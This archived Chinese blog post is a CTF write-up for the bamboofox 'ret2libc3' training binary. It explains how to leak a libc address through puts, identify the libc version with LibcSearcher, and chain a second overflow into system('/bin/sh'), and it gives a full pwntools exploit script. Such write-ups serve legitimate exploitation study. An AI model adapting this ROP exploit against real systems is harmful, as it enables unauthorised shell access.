---
title: ret2libc3-bamboofox
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/83
published_at: '2022-03-12'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- Hugo
- FixIt
- Writeup
summary: 思路通过获取已经运行过的函数的信息，计算得出libc的版本，由于特定版本的偏移量是固定的，可以计算出来system和bin/sh的地址 然后通过构建ROP链执行system(’/bin/sh') 构建计算puts函数的pltputs_plt
  = elf.plt['puts'] 获取__libc_start_main的g...
license: 版权归原作者所有
content_hash: sha256:d9a6ce548b6ddcfcd35f6aa4ad09170d7bfa6dde95dac8b1fe1dedaddd3e7f3a
---

> **原文标题**：ret2libc3-bamboofox
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/83>
> **发布日期**：2022-03-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-01-29，文中内容可能已过时。

## 思路

通过获取已经运行过的函数的信息，计算得出libc的版本，由于特定版本的偏移量是固定的，可以计算出来system和bin/sh的地址

然后通过构建ROP链执行system(’/bin/sh')

## 构建

计算puts函数的`pltputs_plt = elf.plt['puts']`

获取__libc_start_main的got表`libc_start_main_got = elf.got['__libc_start_main']`

获取main函数的内存地址`main_address = elf.symbols['main']`

使用recv函数截断数据 u32解包，得到__libc_start_main的地址`libc_start_main_address = u32(p.recv()[:4])`

使用LibcSearcher算出libc版本

再计算出偏移量 再次通过溢出即可

在main函数处执行需要将溢出点再向前移8个字节的长度

### payload

```
from pwn import *
from LibcSearcher import *
#context.log_level = 'debug'
p = process("./ret2libc3")
elf = ELF('./ret2libc3')

puts_plt = elf.plt['puts']
libc_start_main_got = elf.got['__libc_start_main']
main_address = elf.symbols['main']

payload = flat(['a'*112,puts_plt,main_address,libc_start_main_got])
p.sendlineafter('!?',payload)

##calculate real address
libc_start_main_address = u32(p.recv()[:4])
libc = LibcSearcher('__libc_start_main',libc_start_main_address)
libcbase = libc_start_main_address-libc.dump('__libc_start_main')
system_addr = libcbase + libc.dump ('system')
bin_sh_addr = libcbase + libc.dump ('str_bin_sh')

payload = flat (['A'* 104 , system_addr ,0 , bin_sh_addr])
p.sendline(payload)

p.interactive()
```
